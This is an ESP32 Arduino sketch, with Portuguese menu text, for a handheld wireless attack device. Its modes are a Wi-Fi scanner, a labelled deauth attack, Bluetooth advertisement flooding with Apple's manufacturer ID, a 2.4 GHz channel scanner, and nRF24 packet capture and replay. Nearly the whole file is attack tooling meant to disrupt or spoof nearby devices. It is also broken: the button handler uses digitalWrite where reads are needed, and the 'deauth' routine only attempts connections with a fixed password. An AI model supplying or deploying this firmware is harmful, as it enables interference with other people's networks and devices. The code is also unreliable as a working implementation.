#include <SPI.h>
#include <Wire.h>
#include <WiFi.h>
#include <BLEDevice.h>
#include <BLEUtils.h>
#include <BLEScan.h>
#include <Adafruit_GFX.h>
#include <Adafruit_SSD1306.h>
#include <RF24.h>

#define SCREEN_WIDTH 128
#define SCREEN_HEIGHT 64
#define OLED_RESET    -1
Adafruit_SSD1306 display(SCREEN_WIDTH, SCREEN_HEIGHT, &Wire, OLED_RESET);

#define BTN_UP      32
#define BTN_DOWN    33
#define BTN_LEFT    25
#define BTN_RIGHT   26
#define BTN_SELECT  34 
#define LED_STATUS  27

#define H_CE        16
#define H_CSN       15
#define H_SCK       14
#define H_MISO      12
#define H_MOSI      13

#define V_CE        22
#define V_CSN       21
#define V_SCK       18
#define V_MISO      19
#define V_MOSI      23

SPIClass hspi(HSPI);
SPIClass vspi(VSPI);
RF24 radio1(H_CE, H_CSN);
RF24 radio2(V_CE, V_CSN);

enum MenuState { MENU_MAIN, STATE_SCAN_WIFI, STATE_ATTACK_WIFI, STATE_SPAM_BLE, STATE_SCAN_RF, STATE_REPLAY_RF };
MenuState currentState = MENU_MAIN;
int menuIndex = 0;
const int totalMenuItems = 5;
const char* menuLabels[totalMenuItems] = {
  "1. Scanner Wi-Fi",
  "2. Ataque Deauth",
  "3. Spam BLE",
  "4. Scanner RF 2.4G",
  "5. Sniffer/Replay"
};

bool attackActive = false;
uint8_t rfBuffer[32];
uint8_t rfPayloadSize = 0;
String targetSSID = "";
unsigned long lastDebounceTime = 0;
unsigned long debounceDelay = 200;

void setup() {
  Serial.begin(115200);
  pinMode(BTN_UP, INPUT_PULLUP);
  pinMode(BTN_DOWN, INPUT_PULLUP);
  pinMode(BTN_LEFT, INPUT_PULLUP);
  pinMode(BTN_RIGHT, INPUT_PULLUP);
  pinMode(BTN_SELECT, INPUT); 
  pinMode(LED_STATUS, OUTPUT);
  digitalWrite(LED_STATUS, LOW);

  Wire.begin(4, 5);
  display.begin(SSD1306_SWITCHCAPVCC, 0x3C);
  display.clearDisplay();
  display.setTextSize(1);
  display.setTextColor(SSD1306_WHITE);
  display.setCursor(10, 20);
  display.println("SISTEMA INICIANDO...");
  display.display();

  hspi.begin(H_SCK, H_MISO, H_MOSI, H_CSN);
  radio1.begin(&hspi);

  vspi.begin(V_SCK, V_MISO, V_MOSI, V_CSN);
  radio2.begin(&vspi);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(1000);
}

void loop() {
  handleButtons();
  switch (currentState) {
    case MENU_MAIN: drawMenu(); break;
    case STATE_SCAN_WIFI: runWifiScanner(); break;
    case STATE_ATTACK_WIFI: runWifiAttack(); break;
    case STATE_SPAM_BLE: runBleSpam(); break;
    case STATE_SCAN_RF: runRfScanner(); break;
    case STATE_REPLAY_RF: runRfReplay(); break;
  }
}

void handleButtons() {
  if ((millis() - lastDebounceTime) < debounceDelay) return;
  if (digitalWrite(BTN_DOWN) == LOW) {
    lastDebounceTime = millis();
    if (currentState == MENU_MAIN) menuIndex = (menuIndex + 1) % totalMenuItems;
  }
  else if (digitalWrite(BTN_UP) == LOW) {
    lastDebounceTime = millis();
    if (currentState == MENU_MAIN) menuIndex = (menuIndex - 1 + totalMenuItems) % totalMenuItems;
  }
  else if (digitalWrite(BTN_SELECT) == HIGH) { 
    lastDebounceTime = millis();
    if (currentState == MENU_MAIN) {
      currentState = (MenuState)(menuIndex + 1);
      attackActive = false;
    } else {
      attackActive = !attackActive;
      digitalWrite(LED_STATUS, attackActive ? HIGH : LOW);
    }
  }
  else if (digitalWrite(BTN_LEFT) == LOW) {
    lastDebounceTime = millis();
    currentState = MENU_MAIN;
    attackActive = false;
    digitalWrite(LED_STATUS, LOW);
    WiFi.disconnect();
  }
}

void drawMenu() {
  display.clearDisplay();
  display.setCursor(0, 0);
  display.println("--- DISPOSITIVO RF ---");
  display.println("----------------------");
  for (int i = 0; i < totalMenuItems; i++) {
    display.print(i == menuIndex ? "> " : "  ");
    display.println(menuLabels[i]);
  }
  display.display();
}

void runWifiScanner() {
  display.clearDisplay();
  display.setCursor(0, 0);
  display.println("[ Escaneando Redes ]");
  display.display();
  int n = WiFi.scanNetworks();
  display.clearDisplay();
  display.setCursor(0, 0);
  if (n == 0) {
    display.println("Nenhuma rede encontrada");
  } else {
    display.printf("%d Redes Encontradas:\n", n);
    for (int i = 0; i < min(n, 5); ++i) {
      display.printf("%d: %s (%d)\n", i+1, WiFi.SSID(i).substring(0, 10).c_str(), WiFi.RSSI(i));
      if(i == 0) targetSSID = WiFi.SSID(i);
    }
  }
  display.println("\n[Esq] Voltar");
  display.display();
  delay(2000);
}

void runWifiAttack() {
  display.clearDisplay();
  display.setCursor(0, 0);
  display.println("[ ATAQUE WI-FI ]");
  display.printf("Alvo: %s\n", targetSSID.length() > 0 ? targetSSID.c_str() : "Nenhum");
  display.println("----------------------");
  if (attackActive) {
    display.println("STATUS: ATACANDO...");
    WiFi.disconnect();
    WiFi.begin(targetSSID.c_str(), "1234567890");
    digitalWrite(LED_STATUS, millis() % 200 < 100 ? HIGH : LOW);
  } else {
    display.println("STATUS: PRONTO");
    display.println("[Sel] Iniciar Ataque");
  }
  display.println("[Esq] Voltar");
  display.display();
}

void runBleSpam() {
  display.clearDisplay();
  display.setCursor(0, 0);
  display.println("[ SPAM BLUETOOTH ]");
  display.println("----------------------");
  if (attackActive) {
    display.println("STATUS: INUNDANDO...");
    BLEAdvertising *pAdvertising = BLEDevice::getAdvertising();
    BLEBeacon oBeacon = BLEBeacon();
    oBeacon.setManufacturerId(0x4C00);
    BLEAdvertisementData oAdvertisementData = BLEAdvertisementData();
    oAdvertisementData.setFlags(0x04);
    oAdvertisementData.setManufacturerData(oBeacon.getData());
    pAdvertising->setAdvertisementData(oAdvertisementData);
    pAdvertising->start();
    delay(10);
    pAdvertising->stop();
  } else {
    display.println("STATUS: PRONTO");
    display.println("[Sel] Iniciar Spam");
  }
  display.println("[Esq] Voltar");
  display.display();
}

void runRfScanner() {
  display.clearDisplay();
  display.setCursor(0, 0);
  display.println("[ SCANNER RF 2.4GHz ]");
  for(int i = 0; i < 16; i++) {
    radio1.setChannel(i * 5);
    radio1.startListening();
    delayMicroseconds(120);
    radio1.stopListening();
    display.print(radio1.testRPD() ? "|" : ".");
  }

  display.println("\n\nMonitorando Ruido...");
  display.println("[Esq] Voltar");
  display.display();
}

void runRfReplay() {
  display.clearDisplay();
  display.setCursor(0, 0);
  display.println("[ SNIFFER / REPLAY ]");
  display.println("----------------------");
  radio1.setChannel(76);
  radio1.openReadingPipe(1, 0xF0F0F0F0E1LL);
  radio1.startListening();
  if (radio1.available()) {
    rfPayloadSize = radio1.getDynamicPayloadSize();
    radio1.read(&rfBuffer, rfPayloadSize);
    digitalWrite(LED_STATUS, HIGH);
    delay(50);
    digitalWrite(LED_STATUS, LOW);
  }
  display.printf("Pkt Capturado: %s\n", rfPayloadSize > 0 ? "SIM" : "NAO");
  if (attackActive && rfPayloadSize > 0) {
    display.println("STATUS: REPLICANDO...");
    radio2.stopListening();
    radio2.setChannel(76);
    radio2.openWritingPipe(0xF0F0F0F0E1LL);
    radio2.write(&rfBuffer, rfPayloadSize);
  } else {
    display.println("STATUS: ESCUTANDO...");
    display.println("[Sel] Executar Replay");
  }
  display.println("[Esq] Voltar");
  display.display();
}
